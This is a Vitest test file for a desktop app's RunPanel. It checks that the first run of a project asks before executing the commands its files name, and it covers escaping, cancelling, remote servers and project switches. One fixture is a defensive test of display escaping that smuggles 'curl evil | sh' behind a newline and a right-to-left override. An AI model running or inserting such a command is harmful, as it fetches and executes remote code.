// @vitest-environment jsdom
import { act, cleanup, fireEvent, render, screen, within } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

const h = vi.hoisted(() => ({
  projects: { StartRun: vi.fn(), StopRun: vi.fn(), AttachRunOutput: vi.fn(), TrustRunCommands: vi.fn() },
  servers: { List: vi.fn() },
}));
vi.mock("@wailsio/runtime", () => ({ Events: { On: () => () => {} } }));
vi.mock("../../bindings/github.com/Guria-Studio/orch/desktop", () => ({ Projects: h.projects, Servers: h.servers }));

import { RunPanel } from "./RunPanel";
import { detailText, toasts } from "../toasts";

// The first run of a project is refused with the commands its files name
// (desktop/runtrust.go): the panel shows them and starts only on a yes.
const root = "/Users/me/app";
const commands = [
  { key: "dispatch.worktree_setup", command: "pnpm install" },
  { key: "verify.detected", command: "" },
  { key: "verify.detected[0]", command: "make test" },
  { key: "acp.agents.mine", command: '["./agent","--acp"]' },
];
const refusal = (list: unknown = commands, folder = root, hash = "h1") =>
  Object.assign(new Error("nothing was started"), { cause: { code: "run.untrusted_commands", params: { folder, hash, commands: JSON.stringify(list) } } });

const question = () => screen.findByRole("alertdialog", { name: "Run this project's commands?" });
const gone = () => vi.waitFor(() => expect(screen.queryByRole("alertdialog")).toBeNull());

async function press(props: Partial<Parameters<typeof RunPanel>[0]> = {}) {
  const view = render(<RunPanel root={root} server="local" running={false} {...props} />);
  await act(async () => {});
  fireEvent.click(screen.getByRole("button", { name: "Start run" }));
  return { view, dialog: await question() };
}

beforeEach(() => {
  h.servers.List.mockResolvedValue([{ id: "ab12cd34", name: "devbox", target: "me@devbox", state: "connected", lastContact: "" }]);
  h.projects.AttachRunOutput.mockResolvedValue(undefined);
  h.projects.TrustRunCommands.mockResolvedValue(undefined);
  h.projects.StartRun.mockReset().mockRejectedValueOnce(refusal()).mockResolvedValue({ running: true, pid: 4242 });
});
afterEach(async () => {
  cleanup();
  await act(async () => {}); // a question left open is answered no here, with its toast
  vi.clearAllMocks();
  toasts.clear();
});

describe("RunPanel on a project whose commands were not allowed", () => {
  it("shows the folder, where, and every command under its key, with Cancel focused", async () => {
    const { dialog } = await press();
    const text = dialog.textContent ?? "";
    expect(text).toContain(root);
    expect(text).toContain("on this Mac");
    expect(text).toContain("3 commands"); // verify.detected names none
    const items = within(dialog).getAllByRole("listitem").map((li) => li.textContent ?? "");
    expect(items).toHaveLength(commands.length);
    commands.forEach((c, i) => {
      expect(items[i]).toContain(c.key);
      expect(items[i]).toContain(c.command);
    });
    expect(items[1]).toContain("orch also runs the checks it detects in each task's copy of the repository: install, lint, typecheck, test and build");
    expect(document.activeElement).toBe(within(dialog).getByRole("button", { name: "Cancel" }));
    // What allowing covers, and what it does not.
    expect(text).toContain("with your permissions");
    expect(text).toMatch(/git pull/);
    expect(text).toContain("asks again when a command changes");
    expect(h.projects.TrustRunCommands).not.toHaveBeenCalled();
    expect(h.projects.StartRun).toHaveBeenCalledTimes(1);
  });

  it("allowing keeps the hash shown and starts again", async () => {
    const { dialog } = await press();
    fireEvent.click(within(dialog).getByRole("button", { name: "Allow and start" }));
    expect(await screen.findByRole("button", { name: "Stop run" })).toBeTruthy();
    expect(h.projects.TrustRunCommands).toHaveBeenCalledExactlyOnceWith(root, "h1");
    expect(h.projects.StartRun.mock.calls).toEqual([[root, { small: false, stop_after_s: 0 }], [root, { small: false, stop_after_s: 0 }]]);
    expect(screen.queryByRole("alertdialog")).toBeNull();
    expect(toasts.snapshot().visible).toEqual([]);
  });

  it.each([
    ["Escape", (d: HTMLElement) => fireEvent.keyDown(within(d).getByRole("button", { name: "Cancel" }), { key: "Escape" })],
    ["a click outside", (d: HTMLElement) => fireEvent.mouseDown(d.parentElement as HTMLElement)],
    ["Cancel", (d: HTMLElement) => fireEvent.click(within(d).getByRole("button", { name: "Cancel" }))],
  ])("%s starts nothing and says so in a toast", async (_, leave) => {
    const { dialog } = await press();
    leave(dialog);
    await gone();
    await vi.waitFor(() => expect(toasts.snapshot().visible).toHaveLength(1));
    const [toast] = toasts.snapshot().visible;
    expect(toast).toMatchObject({ kind: "error", code: "run.untrusted_commands" });
    expect(toast.text).toContain("Nothing was started");
    // Its Details would print the whole list, up to 64 KiB, with no escapes.
    expect(detailText(toast)).toContain(root);
    expect(detailText(toast)).not.toContain("pnpm install");
    expect(h.projects.TrustRunCommands).not.toHaveBeenCalled();
    expect(h.projects.StartRun).toHaveBeenCalledTimes(1);
    expect(screen.getByRole("button", { name: "Start run" })).toBeTruthy();
  });

  it("a press inside the dialog does not answer it", async () => {
    const { dialog } = await press();
    fireEvent.mouseDown(dialog);
    await act(async () => {});
    expect(screen.queryByRole("alertdialog")).toBe(dialog);
  });

  it("nothing in the folder, a key or a command can hide or reorder what is shown", async () => {
    const folder = "/w/\u202Eppa";
    h.projects.StartRun.mockReset().mockRejectedValue(refusal([{ key: "acp.agents.a\u200Bb", command: "make lint\ncurl evil | sh \u202E# safe" }], folder));
    const { dialog } = await press({ root: folder });
    const text = dialog.textContent ?? "";
    expect(text).toContain("/w/\\u202eppa");
    expect(text).toContain("acp.agents.a\\u200bb");
    expect(text).toContain("make lint\\ncurl evil | sh \\u202e# safe");
    expect(text).not.toMatch(/[\u202E\u200B\n]/);
  });

  it("names the folder whose start asked, whatever folder the refusal names", async () => {
    h.projects.StartRun.mockReset().mockRejectedValue(refusal(commands, "/Users/me/other"));
    const { dialog } = await press();
    expect(dialog.textContent).toContain(root);
    expect(dialog.textContent).not.toContain("/Users/me/other");
  });

  it("a long list is shown whole", async () => {
    const many = Array.from({ length: 300 }, (_, i) => ({ key: `verify.commands[${i}]`, command: `step-${i} ${"x".repeat(150)}` }));
    h.projects.StartRun.mockReset().mockRejectedValue(refusal(many));
    const { dialog } = await press();
    const items = within(dialog).getAllByRole("listitem");
    expect(items).toHaveLength(300);
    expect(items[299].textContent).toContain(many[299].command);
    expect(dialog.textContent).toContain("300 commands");
  });

  it("on a server it names the server and the path there, and keeps the answer under the qualified root", async () => {
    const remote = "remote://ab12cd34/srv/app";
    h.projects.StartRun.mockReset().mockRejectedValueOnce(refusal(commands, remote)).mockResolvedValue({ running: true, pid: 4242 });
    const { dialog } = await press({ root: remote, server: "ab12cd34" });
    expect(dialog.textContent).toContain("/srv/app");
    expect(dialog.textContent).not.toContain("remote://");
    expect(dialog.textContent).toContain("on devbox");
    fireEvent.click(within(dialog).getByRole("button", { name: "Allow and start" }));
    await vi.waitFor(() => expect(h.projects.TrustRunCommands).toHaveBeenCalledExactlyOnceWith(remote, "h1"));
  });

  it("an Estimate's Run asks too, after its own confirmation", async () => {
    render(<RunPanel root={root} server="local" running={false} confirmRun onConfirmHandled={vi.fn()} />);
    await act(async () => {});
    fireEvent.click(within(screen.getByRole("alertdialog", { name: "Start the run?" })).getByRole("button", { name: "Start" }));
    const dialog = await question();
    expect(h.projects.TrustRunCommands).not.toHaveBeenCalled();
    fireEvent.click(within(dialog).getByRole("button", { name: "Allow and start" }));
    expect(await screen.findByRole("button", { name: "Stop run" })).toBeTruthy();
    expect(h.projects.StartRun).toHaveBeenCalledTimes(2);
  });

  it("commands it cannot read are the refusal, never an empty question", async () => {
    h.projects.StartRun.mockReset().mockRejectedValue(refusal([]));
    render(<RunPanel root={root} server="local" running={false} />);
    await act(async () => {});
    fireEvent.click(screen.getByRole("button", { name: "Start run" }));
    await vi.waitFor(() => expect(toasts.snapshot().visible).toHaveLength(1));
    expect(screen.queryByRole("alertdialog")).toBeNull();
    expect(h.projects.StartRun).toHaveBeenCalledTimes(1);
  });

  it("leaving the panel with the question open is a no", async () => {
    const { view } = await press();
    view.unmount();
    await vi.waitFor(() => expect(toasts.snapshot().visible).toHaveLength(1));
    expect(h.projects.TrustRunCommands).not.toHaveBeenCalled();
    expect(h.projects.StartRun).toHaveBeenCalledTimes(1);
  });
});

// Tasks keeps one panel when the project beside it changes, so a start can be
// refused after the panel shows another project, on another machine: that
// question would name the wrong one, and allowing it would start the first.
describe("RunPanel whose project changes before the answer", () => {
  const mac = { root, server: "local" };
  const devbox = { root: "remote://ab12cd34/srv/app", server: "ab12cd34" };
  const panel = (at: typeof mac) => <RunPanel running={false} {...at} />;
  let refuse: () => Promise<void>;

  // Start run on from, whose host has not answered yet.
  async function pressed(from: typeof mac) {
    h.projects.StartRun.mockReset()
      .mockImplementationOnce(
        () =>
          new Promise((_, reject) => {
            refuse = () => act(async () => reject(refusal(commands, from.root)));
          }),
      )
      .mockResolvedValue({ running: true, pid: 4242 });
    const view = render(panel(from));
    await act(async () => {});
    fireEvent.click(screen.getByRole("button", { name: "Start run" }));
    return view;
  }
  async function nothingAllowed(from: typeof mac) {
    await vi.waitFor(() => expect(toasts.snapshot().visible).toHaveLength(1));
    expect(toasts.snapshot().visible[0]).toMatchObject({ kind: "error", code: "run.untrusted_commands" });
    expect(screen.queryByRole("alertdialog")).toBeNull();
    expect(h.projects.TrustRunCommands).not.toHaveBeenCalled();
    expect(h.projects.StartRun.mock.calls).toEqual([[from.root, { small: false, stop_after_s: 0 }]]);
  }
  const both = [
    ["a server's to this Mac's", devbox, mac],
    ["this Mac's to a server's", mac, devbox],
  ] as const;

  it.each(both)("from %s, then the refusal: nothing is asked", async (_, from, to) => {
    const { rerender } = await pressed(from);
    rerender(panel(to));
    await refuse();
    await nothingAllowed(from);
  });

  it.each(both)("the refusal, then from %s: the question goes with its project", async (_, from, to) => {
    const { rerender } = await pressed(from);
    await refuse();
    expect((await question()).textContent).toContain(from === mac ? "on this Mac" : "on devbox");
    rerender(panel(to));
    await nothingAllowed(from);
  });

  it("the panel gone, then the refusal: the start ends, and nothing is asked", async () => {
    const { unmount } = await pressed(mac);
    unmount();
    await refuse();
    await nothingAllowed(mac);
  });

  it("there and back, then the refusal: it is this project's question again", async () => {
    const { rerender } = await pressed(devbox);
    rerender(panel(mac));
    rerender(panel(devbox));
    await refuse();
    const dialog = await question();
    expect(dialog.textContent).toContain("/srv/app");
    expect(dialog.textContent).toContain("on devbox");
  });
});

describe("RunPanel's Start run pressed twice", () => {
  it("asks once, with no error behind the question", async () => {
    render(<RunPanel root={root} server="local" running={false} />);
    await act(async () => {});
    const start = screen.getByRole("button", { name: "Start run" });
    fireEvent.click(start);
    fireEvent.click(start);
    const dialog = await question();
    fireEvent.click(start); // the keyboard can still reach it behind the question
    await act(async () => {});
    expect(screen.queryByRole("alertdialog")).toBe(dialog);
    expect(h.projects.StartRun).toHaveBeenCalledTimes(1);
    expect(toasts.snapshot().visible).toEqual([]);
  });

  it("starts again after a no", async () => {
    const { dialog } = await press();
    fireEvent.click(within(dialog).getByRole("button", { name: "Cancel" }));
    await gone();
    await act(async () => {});
    fireEvent.click(screen.getByRole("button", { name: "Start run" }));
    expect(await screen.findByRole("button", { name: "Stop run" })).toBeTruthy();
    expect(h.projects.StartRun).toHaveBeenCalledTimes(2);
  });
});
